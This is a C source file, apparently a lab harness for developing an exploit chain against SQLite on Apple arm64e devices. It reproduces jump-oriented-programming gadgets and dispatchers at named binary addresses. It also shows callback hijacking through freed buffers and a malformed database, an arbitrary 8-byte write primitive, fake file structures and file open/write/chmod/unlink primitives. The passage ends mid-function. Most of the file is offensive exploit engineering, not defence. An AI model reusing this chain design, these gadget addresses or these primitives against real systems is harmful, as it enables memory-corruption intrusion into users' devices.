/*
 * sim_sqllog.c - sqllog-lab driver (Linux x86_64, SQLite 3.54.0, XZone sim).
 *
 * COPY of agents/xlog-lab/sim_xlog.c + the xSqllog-hook simulation:
 *  - nb_sqllog_target(pArg, db, zSql, iStmt): lab stand-in for the SQL log
 *    callback (SQLITE_CONFIG_SQLLOG): void (*)(void*, sqlite3*, const char*, int).
 *    It logs NBSQL_HOOK with all 4 arguments and the text of zSql.
 *  - built with -DSQLITE_ENABLE_SQLLOG so sqlite3Config has xSqllog /
 *    pSqllogArg (same layout as the Apple 27.3 binary: xLog, pLogArg,
 *    xSqllog, pSqllogArg).
 *  - mode `probe` prints the real addresses of sqlite3Config.{xLog,pLogArg,
 *    xSqllog,pSqllogArg,xTestCallback,bLocaltimeFault}, gadget and target.
 *  - env NB_SQLLOG_TRACE=1 enables NBSQL_TRACE (in vdbeInvokeSqllog) and
 *    NBSQL_HOOK; NB_SQLLOG_DUMP=1 dumps each zExpanded to $NB_SQLLOG_DIR.
 *
 * Original header of sim_xlog.c follows.
 *
 * COPY of agents/jop-firstfree/sim_ff.c + the xLog-route simulation:
 *  - nb_xlog_gadget(p, rc, zMsg): lab stand-in for the arm64e gadget
 *    0x19e913078 (reads fn=[p+0x18], arg=[p+0x20], calls fn(arg));
 *  - nb_xlog_target(x): lab call target (returns 0 so it is also a benign
 *    xTestCallback for sqlite3FaultSim);
 *  - mode `probe` prints the real addresses of sqlite3Config.{xLog,pLogArg,
 *    xTestCallback,bLocaltimeFault} in this binary (non-PIE, fixed);
 *  - env NB_XLOG_TRACE=1 enables the NBXLOG_LOG / NBXLOG_RENDER traces.
 *
 * Original header of sim_jop.c follows.
 *
 * sim_jop.c - lab driver for the jop-lab experiments (Linux x86_64, XZone sim).
 *
 * Based on agents/arb-write/sim_arb.c (VACUUM main INTO on a READONLY
 * connection, same path as backupd). Adds the simulation of the arm64e JOP
 * swap xFree -> gadget 0x19e913078 (lab: arm64e gadget semantics reproduced
 * in C: for a freed buffer p, fn = *(u64*)(p+0x18), x0 = *(u64*)(p+0x20),
 * call fn(x0, ...)).
 *
 * env NB_JOP_ARM=1  : arm the hook when OP_SetCookie idx==0 is written after
 *                     the idx==301 pivot (page_size 1024 montage, patch_jop.py)
 * env NB_JOP_TRACE=1: log every sqlite3_free after arming (ptr, size, q3/q4,
 *                     first 48 bytes)  [default on]
 * env NB_JOP_CALL=1 : if q3 == &nb_jop_target (a known function address put in
 *                     the buffer content), call nb_jop_target(q4)
 * env NB_JOP_MAX=n  : max frees to log (default 40)
 * env XZ_PIVOT_LOW  : canary page low32 (optional, same as sim_arb.c)
 * env NB_SETCOOKIE / NB_FTSTAB / NB_DBG / NB_TRACE : traces from the patches
 *
 * usage: sim_jop run <malformed.db> <out.db>
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <errno.h>
#include <dirent.h>
#include <signal.h>
#include <ucontext.h>
#include <execinfo.h>
#include "sqlite3.h"
#include "xz_sim.h"

static volatile uint32_t *g_canary = 0;

extern void *nb_ftstabs[32];
extern int nb_nftstab;
extern int nb_jop_armed;
extern int nb_jop_want_arm;
extern long nb_jop_free_count;
extern int nb_jop_memtrace;

int nb_jop_memtrace = 0;
int nb_ff_trace = 0;
static int g_jop_trace = 1;
static int g_jop_call = 0;
static int g_jop_bt = 0;
static int g_jop_bt_max = 3;
static long g_jop_max = 40;
static unsigned long g_jop_target_x = 0;
static int g_jop_target_hits = 0;

void nb_jop_target(unsigned long x){
  g_jop_target_x = x;
  g_jop_target_hits++;
  fprintf(stderr, "NBJOP_TARGET x=0x%016lx hits=%d\n", x, g_jop_target_hits);
}

/* ---------------- sqllog-lab additions ---------------- */
/* Writable SQL text buffer used by the OP_SqlExec payload experiments. */
unsigned char nb_sql_text[256] __attribute__((aligned(8)));
/* SQLITE_ENABLE_SQLLOG expects the application to provide this init hook
** (the shell uses it to configure SQLLOG from the environment).  No-op. */
void sqlite3_init_sqllog(void){}
int nb_sqllog_trace = 0;
extern void *nb_sqllog_cfg_xsqllog(void);
extern void *nb_sqllog_cfg_psqllogarg(void);
static unsigned long g_sqllog_hits = 0;
static unsigned long g_sqllog_by[4] = {0,0,0,0};
static unsigned long g_sqllog_last_arg = 0;
static unsigned long g_sqllog_min_len = (unsigned long)-1, g_sqllog_max_len = 0;
static int g_sqllog_dump = 0;

/* Lab stand-in for the SQLITE_CONFIG_SQLLOG callback:
** void (*xSqllog)(void *pArg, sqlite3 *db, const char *zSql, int iStmt). */
void nb_sqllog_target(void *pArg, void *db, const char *zSql, int iStmt){
  unsigned long len = 0;
  g_sqllog_hits++;
  if( iStmt>=0 && iStmt<4 ) g_sqllog_by[iStmt]++;
  g_sqllog_last_arg = (unsigned long)pArg;
  if( zSql ){
    len = (unsigned long)strlen(zSql);
    if( len < g_sqllog_min_len ) g_sqllog_min_len = len;
    if( len > g_sqllog_max_len ) g_sqllog_max_len = len;
  }
  fprintf(stderr, "NBSQL_HOOK n=%lu pArg=0x%016lx db=%p zSql=%p iStmt=%d len=%lu sql=%.200s\n",
          g_sqllog_hits, (unsigned long)pArg, db, (void*)zSql, iStmt, len,
          zSql ? zSql : "(null)");
  if( g_sqllog_dump ){
    const char *dir = getenv("NB_SQLLOG_DIR");
    if( dir ){
      char path[512];
      snprintf(path, sizeof(path), "%s/sql_%03lu.txt", dir, g_sqllog_hits);
      FILE *f = fopen(path, "wb");
      if( f ){ if( zSql ) fwrite(zSql, 1, strlen(zSql), f); else fwrite("(null)", 1, 6, f); fclose(f); }
    }
  }
}

/* ---------------- xlog-sqllog-chain-lab additions ---------------- */
/* Stand-ins copied from agents/chain2-lab/sim_chain2.c (same Apple 27.3 field
 * layouts: unixClose 0x19e7eb618, write-8 thunk 0x19e803ff8, aSyscall.munmap
 * slot) + the dispatcher A replica (ImageIO _Launch 0x187e00ca8):
 *   nb_dispA(p): fn=[p+0x10], a0=[p+0x18], a1=[p+0x20]; fn(a0, a1, zExp, 1);
 *                success bit (w0==0) OR-ed into [p+0x28]; struct not modified. */
volatile int nb_munmap_orig_hits = 0;
static unsigned long nb_lab_fake_munmap(unsigned long a, unsigned long b){
  nb_munmap_orig_hits++;
  fprintf(stderr, "NBXSC_MUNMAP_ORIG called a=0x%016lx b=0x%016lx (slot NOT swapped)\n", a, b);
  return 0;
}
unsigned long nb_asys_munmap_slot = 0;   /* set in main() to &nb_lab_fake_munmap */
unsigned char nb_fake_unixfile[0xc0] __attribute__((aligned(8), used));   /* A0  */
unsigned char nb_fake_unixfile2[0xc0] __attribute__((aligned(8), used));  /* A0b */
unsigned char nb_src[16] __attribute__((aligned(8), used));
unsigned char nb_src2[16] __attribute__((aligned(8), used));
volatile unsigned long nb_write_target = 0xCAFEBABE12345678UL;
volatile unsigned long nb_write_target2 = 0x0BADF00DCAFE1234UL;
volatile int nb_write8_hits = 0, nb_unixclose_hits = 0, nb_target2_hits = 0;
volatile unsigned long nb_dispA_hits = 0;
volatile int nb_dispRreal_hits = 0, nb_dispC_hits = 0;
volatile int nb_dispA_ok = 0;
static unsigned long g_t2_x0 = 0, g_t2_db = 0;
static int g_t2_x3 = -1;
static char g_t2_sql[256];

/* Second 4-argument target, xSqllog-shaped: target2(X0, db, zExpanded, 1). */
int nb_sqllog_target2(void *x0, void *db, const char *zSql, int x3){
  nb_target2_hits++;
  g_t2_x0 = (unsigned long)x0; g_t2_db = (unsigned long)db; g_t2_x3 = x3;
  if( zSql ) snprintf(g_t2_sql, sizeof(g_t2_sql), "%.200s", zSql); else g_t2_sql[0] = 0;
  fprintf(stderr, "NBXSC_TARGET2 X0=0x%016lx db=%p x3=%d len=%zu sql=%.200s\n",
          (unsigned long)x0, db, x3, zSql ? strlen(zSql) : 0UL, zSql ? zSql : "(null)");
  return 0;
}

/* Dispatcher A replica (ImageIO _Launch 0x187e00ca8, cf. sqllog-static §3). */
unsigned long nb_dispA(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[2], a0 = q[3], a1 = q[4];
  unsigned long r;
  unsigned old_lo, old_hi, new_lo;
  (void)x1;
  if( fn == 0 ) return 0;
  nb_dispA_hits++;
  fprintf(stderr, "NBXSC_DISPA p=%p fn=0x%016lx a0=0x%016lx a1=0x%016lx\n", p, fn, a0, a1);
  r = ((unsigned long (*)(unsigned long, unsigned long, const char *, int))fn)(a0, a1, x2, x3);
  /* real _Launch 0x187e00ca8 tail: cmp w0,#0 ; cset w8,eq ; ldr w9,[x19,#0x28] ;
   * orr w8,w9,w8 ; str w8,[x19,#0x28]  -> 32-bit store (high 32 bits zeroed). */
  old_lo = ((unsigned int *)&q[5])[0]; old_hi = ((unsigned int *)&q[5])[1];
  new_lo = old_lo | ((r & 0xffffffffUL) == 0 ? 1u : 0u);
  ((unsigned int *)&q[5])[0] = new_lo; ((unsigned int *)&q[5])[1] = 0;
  nb_dispA_ok = (int)(new_lo & 1u);
  fprintf(stderr, "NBXSC_DISPA_RET r=0x%016lx [p+0x28] 32-bit store old=%08x|%08x -> %08x|00000000\n",
          r, old_hi, old_lo, new_lo);
  return r;
}

/* Dispatcher R_real = vrai R 27.3 (_ccrng_schedule_timer_notify_reseed 0x1d5351ecc):
 *   ldr x8,[x0,#0x10] ; blraaz x8 ; str x0,[x19,#0x20] ; ret
 *   fn=[p+0x10]; r = fn(p, x1, x2, x3)   (x0 = p lui-meme, PAS un champ)
 *   [p+0x20] = r (64 bits, pas un bit) ; return r. Aucun test de nullite. */
unsigned long nb_dispR_real(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[2], r;
  nb_dispRreal_hits++;
  fprintf(stderr, "NBRR_R n=%d p=%p fn=0x%016lx x1=%p x2=%p x3=%d\n",
          nb_dispRreal_hits, p, fn, x1, (void *)x2, x3);
  r = ((unsigned long (*)(void *, void *, const char *, int))fn)(p, x1, x2, x3);
  q[4] = r;
  fprintf(stderr, "NBRR_R_RET stored [p+0x20]=0x%016lx\n", r);
  return r;
}

/* Dispatcher C = IOKit ___IOUSBDeviceDataRelease 0x18f3b81c8:
 *   ldp x8,x2,[x0,#0x20] ; ldr x1,[x0,#0x30] ; mov x0,x8 ; braaz x2
 *   fn=[p+0x28]; a0=[p+0x20]; a1=[p+0x30]; fn(a0, a1, fn, x3) ; return x0(fn). */
unsigned long nb_dispC(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[5], a0 = q[4], a1 = q[6], r;
  (void)x1; (void)x2;
  nb_dispC_hits++;
  fprintf(stderr, "NBRR_C n=%d p=%p fn=0x%016lx a0=0x%016lx a1=0x%016lx x3=%d\n",
          nb_dispC_hits, p, fn, a0, a1, x3);
  if( fn == 0 ){ fprintf(stderr, "NBRR_C fn==0 -> return 0\n"); return 0; }
  r = ((unsigned long (*)(unsigned long, unsigned long, unsigned long, int))fn)(a0, a1, fn, x3);
  fprintf(stderr, "NBRR_C_RET r=0x%016lx\n", r);
  return r;
}
/* ---------------- fdcap-lab additions ---------------- */
/* Spare writable cells around the fake structs (BSS). */
unsigned char nb_pad_before[0x400] __attribute__((used));
unsigned char nb_pad_between[0x400] __attribute__((used));
unsigned char nb_cells[0x400] __attribute__((aligned(16), used));

volatile int nb_dispR_hits=0, nb_open_hits=0, nb_open1_hits=0, nb_creat_hits=0, nb_write_hits=0,
             nb_trunc_hits=0, nb_chmod_hits=0, nb_close_hits=0, nb_mkdir_hits=0, nb_unlink_hits=0;
volatile int nb_open2_hits=0, nb_pwrite_hits=0, nb_lseek_hits=0;
volatile long nb_last_fd = -1;
volatile long nb_w_rc = -777, nb_t_rc = -777, nb_c_rc = -777, nb_cl_rc = -777, nb_mk_rc = -777, nb_un_rc = -777;
volatile long nb_pw_rc = -777, nb_ls_rc = -777;
volatile unsigned long nb_pw_off = 0;
static char nb_open_path[160];
static unsigned long nb_open_flags = 0;

/* Dispatcher R (lab stand-in for a signed "call fn(a0,a1) then store the full
 * return value at [p+0x28]" dispatcher, same field layout as dispA):
 *   fn=[p+0x10], a0=[p+0x18], a1=[p+0x20]; call fn(a0, a1, x2, x3);
 *   store the 64-bit result at [p+0x28]; return it.
 * (dispA stores only the w0==0 bit; R stores w0.) */
unsigned long nb_dispR(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn, a0, a1, r;
  (void)x1;
  fn = q[2]; a0 = q[3]; a1 = q[4];
  nb_dispR_hits++;
  fprintf(stderr, "NBFC_DISPR n=%d p=%p fn=0x%016lx a0=0x%016lx a1=0x%016lx x3=%d\n",
          nb_dispR_hits, p, fn, a0, a1, x3);
  if( fn == 0 ){ fprintf(stderr, "NBFC_DISPR fn==0 -> return 0\n"); return 0; }
  r = ((unsigned long (*)(unsigned long, unsigned long, const char *, int))fn)(a0, a1, x2, x3);
  q[5] = r;
  fprintf(stderr, "NBFC_DISPR_RET stored [p+0x28]=0x%016lx\n", r);
  return r;
}

/* Lab stand-in for aSyscall[OPEN] wrapper: open(path, flags, mode).
 * x1=flags is honoured as given; x2 is the third argument on the device (the
 * residual x2 register, e.g. zExpanded).  The lab forces mode 0600 so the
 * file can be read back. */
long nb_lab_open(const char *path, unsigned long flags, unsigned long x2, unsigned long x3){
  int fd;
  (void)x2; (void)x3;
  nb_open_hits++;
  if( path ) snprintf(nb_open_path, sizeof(nb_open_path), "%.150s", path); else nb_open_path[0]=0;
  nb_open_flags = flags;
  fd = open(path, (int)(flags & 0xffffffffUL), 0600);
  nb_last_fd = fd;
  fprintf(stderr, "NBFC_OPEN n=%d path=\"%s\" flags=0x%lx -> fd=%d errno=%d\n",
          nb_open_hits, path ? path : "(null)", flags, fd, fd < 0 ? errno : 0);
  return fd;
}

/* Lab stand-in for a 1-argument open-like function that ignores a1..a3
 * (model: mkstemp/creat-like target): open(path, O_RDWR|O_CREAT|O_TRUNC, 0600). */
/* Lab stand-in for a creat-like 2-argument target: creat(path, mode).  In the
 * R call shape the second argument is a1 = S(fn2) (a code pointer): only its
 * low 12 bits are used as the file mode (unpredictable permission bits). */
long nb_lab_creat(const char *path, unsigned long mode, unsigned long x2, unsigned long x3){
  int fd;
  (void)x2; (void)x3;
  nb_creat_hits++;
  if( path ) snprintf(nb_open_path, sizeof(nb_open_path), "%.150s", path); else nb_open_path[0]=0;
  fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, (mode_t)(mode & 0777UL));
  nb_last_fd = fd;
  fprintf(stderr, "NBFC_CREAT n=%d path=\"%s\" mode_arg=0x%lx (mode=0%o) -> fd=%d errno=%d\n",
          nb_creat_hits, path ? path : "(null)", mode, (unsigned)(mode & 0777UL), fd, fd < 0 ? errno : 0);
  return fd;
}

long nb_lab_open1(const char *path, unsigned long a1, unsigned long a2, unsigned long a3){
  int fd;
  (void)a1; (void)a2; (void)a3;
  nb_open1_hits++;
  if( path ) snprintf(nb_open_path, sizeof(nb_open_path), "%.150s", path); else nb_open_path[0]=0;
  fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0600);
  nb_last_fd = fd;
  fprintf(stderr, "NBFC_OPEN1 n=%d path=\"%s\" (a1..a3 ignored) -> fd=%d errno=%d\n",
          nb_open1_hits, path ? path : "(null)", fd, fd < 0 ? errno : 0);
  return fd;
}

/* open(path, flags, mode = x2 & 0777) : mode transmis. Sur le vrai chemin
 * (R+C -> open), x2 = fn = pointeur de code -> bas 12 bits seulement. */
long nb_lab_open2(const char *path, unsigned long flags, unsigned long x2, unsigned long x3){
  int fd;
  (void)x3;
  nb_open2_hits++;
  if( path && (unsigned long)path < 0x1000UL ){
    nb_last_fd = -1; nb_open_path[0] = 0;
    fprintf(stderr, "NBFC_OPEN2 n=%d path=(bad ptr 0x%lx) -> fd=-1 errno=EFAULT\n",
            nb_open2_hits, (unsigned long)path);
    return -1;
  }
  if( path ) snprintf(nb_open_path, sizeof(nb_open_path), "%.150s", path); else nb_open_path[0]=0;
  nb_open_flags = flags;
  fd = open(path, (int)(flags & 0xffffffffUL), (mode_t)(x2 & 0777UL));
  nb_last_fd = fd;
  fprintf(stderr, "NBFC_OPEN2 n=%d path=\"%s\" flags=0x%lx mode=0%o (x2=0x%lx) -> fd=%d errno=%d\n",
          nb_open2_hits, path ? path : "(null)", flags, (unsigned)(x2 & 0777UL), x2, fd, fd < 0 ? errno : 0);
  return fd;
}

long nb_lab_pwrite(long fd, unsigned long buf, unsigned long count, unsigned long off){
  ssize_t r;
  nb_pwrite_hits++;
  nb_pw_off = off;
  r = pwrite((int)fd, (const void *)buf, (size_t)count, (off_t)off);
  nb_pw_rc = (long)r;
  fprintf(stderr, "NBRR_PWRITE n=%d fd=%ld buf=0x%016lx count=0x%016lx off=%lu -> r=%ld errno=%d\n",
          nb_pwrite_hits, fd, buf, count, off, (long)r, r < 0 ? errno : 0);
  return (long)r;
}

long nb_lab_lseek(long fd, unsigned long off, unsigned long whence, unsigned long x4){
  off_t r;
  (void)x4;
  nb_lseek_hits++;
  r = lseek((int)fd, (off_t)off, (int)(whence & 3UL));
  nb_ls_rc = (long)r;
  fprintf(stderr, "NBRR_LSEEK n=%d fd=%ld off=%lu whence=%lu -> r=%ld errno=%d\n",
          nb_lseek_hits, fd, off, whence & 3UL, (long)r, r < 0 ? errno : 0);
  return (long)r;
}

long nb_lab_write(long fd, unsigned long buf, unsigned long count, unsigned long x4){
  ssize_t r;
  (void)x4;
  nb_write_hits++;
  r = write((int)fd, (const void *)buf, (size_t)count);
  nb_w_rc = (long)r;
  fprintf(stderr, "NBFC_WRITE n=%d fd=%ld buf=0x%016lx count=0x%016lx -> r=%ld errno=%d\n",
          nb_write_hits, fd, buf, count, (long)r, r < 0 ? errno : 0);
  return (long)r;
}

long nb_lab_ftruncate(long fd, unsigned long len, unsigned long x3, unsigned long x4){
  int r;
  (void)x3; (void)x4;
  nb_trunc_hits++;
  r = ftruncate((int)fd, (off_t)len);
  nb_t_rc = r;
  fprintf(stderr, "NBFC_FTRUNC n=%d fd=%ld len=%lu -> r=%d errno=%d\n",
          nb_trunc_hits, fd, len, r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_fchmod(long fd, unsigned long mode, unsigned long x3, unsigned long x4){
  int r;
  (void)x3; (void)x4;
  nb_chmod_hits++;
  r = fchmod((int)fd, (mode_t)(mode & 07777UL));
  nb_c_rc = r;
  fprintf(stderr, "NBFC_FCHMOD n=%d fd=%ld mode=0%o -> r=%d errno=%d\n",
          nb_chmod_hits, fd, (unsigned)(mode & 07777UL), r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_close(long fd, unsigned long a1, unsigned long a2, unsigned long a3){
  int r;
  (void)a1; (void)a2; (void)a3;
  nb_close_hits++;
  r = close((int)fd);
  nb_cl_rc = r;
  fprintf(stderr, "NBFC_CLOSE n=%d fd=%ld -> r=%d errno=%d\n", nb_close_hits, fd, r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_mkdir(const char *path, unsigned long mode, unsigned long x3, unsigned long x4){
  int r;
  (void)x3; (void)x4;
  nb_mkdir_hits++;
  r = mkdir(path, (mode_t)(mode & 07777UL));
  nb_mk_rc = r;
  fprintf(stderr, "NBFC_MKDIR n=%d path=\"%s\" mode=0%o -> r=%d errno=%d\n",
          nb_mkdir_hits, path ? path : "(null)", (unsigned)(mode & 07777UL), r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_unlink(const char *path, unsigned long a1, unsigned long a2, unsigned long a3){
  int r;
  (void)a1; (void)a2; (void)a3;
  nb_unlink_hits++;
  r = unlink(path);
  nb_un_rc = r;
  fprintf(stderr, "NBFC_UNLINK n=%d path=\"%s\" -> r=%d errno=%d\n",
          nb_unlink_hits, path ? path : "(null)", r, r < 0 ? errno : 0);
  return r;
}

static void nb_fdcap_fds(const char *when){
  DIR *d = opendir("/proc/self/fd");
  struct dirent *e;
  if( !d ) return;
  while( (e = readdir(d)) != 0 ){
    char lp[64], tb[256];
    ssize_t n;
    if( e->d_name[0] == '.' ) continue;
    snprintf(lp, sizeof(lp), "/proc/self/fd/%s", e->d_name);
    n = readlink(lp, tb, sizeof(tb)-1);
    if( n < 0 ) continue;
    tb[n] = 0;
    fprintf(stderr, "NBFC_FD %s fd=%s -> %s\n", when, e->d_name, tb);
  }
  closedir(d);
}

static void nb_fdcap_summary(const char *when){
  fprintf(stderr, "NBFC_SUMMARY(%s) dispR=%d open=%d open1=%d creat=%d write=%d ftrunc=%d fchmod=%d close=%d mkdir=%d unlink=%d"
          " last_fd=%ld open_flags=0x%lx path=\"%s\" w_rc=%ld t_rc=%ld c_rc=%ld cl_rc=%ld mk_rc=%ld un_rc=%ld\n",
          when, nb_dispR_hits, nb_open_hits, nb_open1_hits, nb_creat_hits, nb_write_hits, nb_trunc_hits, nb_chmod_hits,
          nb_close_hits, nb_mkdir_hits, nb_unlink_hits, nb_last_fd, nb_open_flags, nb_open_path,
          nb_w_rc, nb_t_rc, nb_c_rc, nb_cl_rc, nb_mk_rc, nb_un_rc);
  fprintf(stderr, "NBRR_SUMMARY(%s) dispRreal=%d dispC=%d open2=%d pwrite=%d lseek=%d pw_rc=%ld pw_off=%lu ls_rc=%ld"
          " last_fd=%ld path=\"%s\" open_flags=0x%lx\n",
          when, nb_dispRreal_hits, nb_dispC_hits, nb_open2_hits, nb_pwrite_hits, nb_lseek_hits,
          nb_pw_rc, (unsigned long)nb_pw_off, nb_ls_rc, nb_last_fd, nb_open_path, nb_open_flags);
}

/* Lab stand-in for F = 0x19e803ff8 (4 insns):
 *   ldr x8,[x0,#8] ; str x8,[x1] ; mov w0,#0 ; ret
 * => *(u64*)arg1 = *(u64*)(arg0+8)  (unconditional 8-byte write) */
unsigned long nb_write8_thunk(unsigned long arg0, unsigned long arg1){
  unsigned long v = *(unsigned long *)(arg0 + 8);
  unsigned long old = *(volatile unsigned long *)arg1;
  *(volatile unsigned long *)arg1 = v;
  nb_write8_hits++;
  fprintf(stderr, "NBXSC_WRITE8 F=write8 dst=0x%016lx old=0x%016lx new=0x%016lx hits=%d\n",
          arg1, old, v, nb_write8_hits);
  return 0;
}

/* Lab stand-in for T = unixClose 0x19e7eb618 (Apple 27.3), same field layout
 * as chain2-lab/sim_chain2.c: reads [A0+0xa0], [A0+0x10], [A0+0x68] (arg0),
 * [A0+0x58] (arg1), calls aSyscall.munmap slot(arg0, arg1), checks bit31 of
 * [A0+0x18] (fd), zeroises A0..A0+0xbf.  Extra args (x1=db, x2=zExpanded in
 * the xSqllog shape; x1=rc, x2=zMsg in the xLog shape) are ignored. */
unsigned long nb_unixclose(unsigned long a0, unsigned long x1, unsigned long x2){
  unsigned char *A = (unsigned char *)a0;
  unsigned long v;
  (void)x2;
  nb_unixclose_hits++;
  fprintf(stderr, "NBXSC_UNIXCLOSE T pFile=0x%016lx x1=0x%lx\n", a0, x1);
  if( a0 == 0 ){ fprintf(stderr, "NBXSC_UNIXCLOSE pFile NULL -> return\n"); return 0; }
  if( a0 != (unsigned long)nb_fake_unixfile && a0 != (unsigned long)nb_fake_unixfile2 )
    fprintf(stderr, "NBXSC_UNIXCLOSE WARNING pFile != A0/A0b\n");
  if( *(unsigned long *)(A + 0xa0) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(a): [pFile+0xa0]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0xa0));
  if( *(unsigned long *)(A + 0x10) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(b): [pFile+0x10]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x10));
  v = *(unsigned long *)(A + 0x68);
  if( v ){
    unsigned long fn = *(volatile unsigned long *)&nb_asys_munmap_slot;
    unsigned long a1 = *(unsigned long *)(A + 0x58);
    fprintf(stderr, "NBXSC_CALL slot(munmap)@%p=0x%016lx arg0=0x%016lx arg1=0x%016lx\n",
            (void *)&nb_asys_munmap_slot, fn, v, a1);
    ((unsigned long (*)(unsigned long, unsigned long, unsigned long))fn)(v, a1, x2);
  }else{
    fprintf(stderr, "NBXSC_UNIXCLOSE [pFile+0x68]==0 -> call skipped\n");
  }
  *(unsigned long *)(A + 0x68) = 0;
  *(unsigned long *)(A + 0x50) = 0; *(unsigned long *)(A + 0x58) = 0; *(unsigned long *)(A + 0x60) = 0;
  {
    unsigned int fd = *(unsigned int *)(A + 0x18);
    if( fd & 0x80000000u )
      fprintf(stderr, "NBXSC_UNIXCLOSE close skipped ([pFile+0x18]=0x%08x)\n", fd);
    else
      fprintf(stderr, "NBXSC_UNIXCLOSE close path fd=%u (lab: aSyscall.close not simulated)\n", fd);
  }
  if( *(unsigned long *)(A + 0x30) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(f): [pFile+0x30]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x30));
  memset(A, 0, 0xc0);
  fprintf(stderr, "NBXSC_UNIXCLOSE zeroised pFile..pFile+0xbf\n");
  return 0;
}

static int nb_zeroed(const unsigned char *p, int n){ int i; for(i=0;i<n;i++) if(p[i]) return 0; return 1; }
static void nb_summary_xsc(const char *when){
  fprintf(stderr, "NBXSC_SUMMARY(%s) sqllog=%lu target2=%d target2_x0=0x%016lx target2_x3=%d"
          " dispa=%lu unixclose=%lu write8=%lu munmap_orig=%lu write_target=0x%016lx"
          " write_target2=0x%016lx a0_zero=%d a0b_zero=%d dispa_ok=%d\n",
          when, g_sqllog_hits, (int)nb_target2_hits, g_t2_x0, g_t2_x3,
          (unsigned long)nb_dispA_hits, (unsigned long)nb_unixclose_hits,
          (unsigned long)nb_write8_hits, (unsigned long)nb_munmap_orig_hits,
          (unsigned long)nb_write_target, (unsigned long)nb_write_target2,
          nb_zeroed(nb_fake_unixfile, 0xc0), nb_zeroed(nb_fake_unixfile2, 0xc0), (int)nb_dispA_ok);
  if( g_t2_sql[0] ) fprintf(stderr, "NBXSC_TARGET2_SQL %s\n", g_t2_sql);
}

/* ---------------- xlog-lab additions ---------------- */
int nb_xlog_trace = 0;
extern void *nb_xlog_cfg_xlog(void);
extern void *nb_xlog_cfg_plogarg(void);
extern void *nb_xlog_cfg_xtest(void);
extern void *nb_xlog_cfg_blocal(void);
static unsigned long g_xlog_gadget_hits = 0;
static int g_xlog_fn_big = 0;
static int g_xlog_fn_small = 0;
static unsigned long g_xlog_fn_arg = 0;

/* Call target: returns 0, so it is also a benign sqlite3FaultSim callback. */
int nb_xlog_target(unsigned long x){
  if( x > 0xffffffffUL ){
    g_xlog_fn_big++;
    g_xlog_fn_arg = x;
    fprintf(stderr, "NBXLOG_TARGET big x=0x%016lx hits_big=%d\n", x, g_xlog_fn_big);
  }else{
    g_xlog_fn_small++;
    fprintf(stderr, "NBXLOG_TARGET small x=%lu (xTestCallback/FaultSim)\n", x);
  }
  return 0;
}

/* Lab stand-in for gadget 0x19e913078: fn=[p+0x18], arg=[p+0x20], call fn(arg). */
void nb_xlog_gadget(void *p, int rc, const char *zMsg){
  unsigned long fn = ((unsigned long *)p)[3];
  unsigned long x0 = ((unsigned long *)p)[4];
  g_xlog_gadget_hits++;
  fprintf(stderr, "NBXLOG_GADGET n=%lu p=%p rc=%d fn=%016lx arg=%016lx zMsg=%.80s\n",
          g_xlog_gadget_hits, p, rc, fn, x0, zMsg ? zMsg : "(null)");
  if( fn ) ((int (*)(unsigned long))fn)(x0);
}

int nb_jop_free_hook(void *p){
  size_t sz = 0;
  size_t i;
  unsigned long q3 = 0, q4 = 0;
  sz = nb_size(p);
  if( g_jop_trace && nb_jop_free_count <= g_jop_max ){
    if( sz >= 0x28 ){
      unsigned long *q = (unsigned long *)p;
      q3 = q[3]; q4 = q[4];
    }
    fprintf(stderr, "NBJOP_FREE n=%ld p=%p sz=%zu fn(q3)=%016lx x0(q4)=%016lx bytes=",
            nb_jop_free_count, p, sz, q3, q4);
    for(i = 0; i < sz && i < 48; i++) fprintf(stderr, "%02x", ((unsigned char *)p)[i]);
    fprintf(stderr, "\n");
    if( g_jop_bt && nb_jop_free_count <= g_jop_bt_max ){
      void *bt[16]; int nbt = backtrace(bt, 16); int i;
      for(i = 1; i < nbt && i < 10; i++) fprintf(stderr, "  NBJOP_BT n=%ld [%d]=%p\n", nb_jop_free_count, i, bt[i]);
    }
  }
  {
    const char *dump = getenv("NB_JOP_DUMP1");
    if( dump && dump[0] && nb_jop_free_count == 1 ){
      FILE *f = fopen(dump, "wb");
      if( f ){ fwrite(p, 1, sz, f); fclose(f); }
    }
  }
  if( g_jop_call && sz >= 0x28 ){
    unsigned long *q = (unsigned long *)p;
    if( (void *)q[3] == (void *)nb_jop_target ){
      fprintf(stderr, "NBJOP_CALL n=%ld p=%p -> nb_jop_target(0x%016lx)\n", nb_jop_free_count, p, q[4]);
      nb_jop_target(q[4]);
      nb_jop_armed = 0;   /* one shot, like the real gadget path */
      return 1;           /* do not free (the gadget does not free p) */
    }
  }
  return 0;
}

static void nb_dump_ftstabs(const char *when){
  int i;
  for (i = 0; i < nb_nftstab && i < 32; i++) {
    unsigned char *p = (unsigned char *)nb_ftstabs[i];
    if (!p) continue;
    fprintf(stderr, "NBFTSTAB_DUMP(%s) i=%d ptr=%p iSavepoint=%08x pad=%08x pSortCsr=%p pConfig=%p pStorage=%p pGlobal=%p\n",
            when, i, (void *)p, (unsigned)*(int *)(p + 0x40), (unsigned)*(int *)(p + 0x44),
            *(void **)(p + 0x38), *(void **)(p + 0x18), *(void **)(p + 0x28), *(void **)(p + 0x30));
  }
}

static void nb_fdcap_summary(const char *when);
static void nb_fdcap_fds(const char *when);
static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[24];
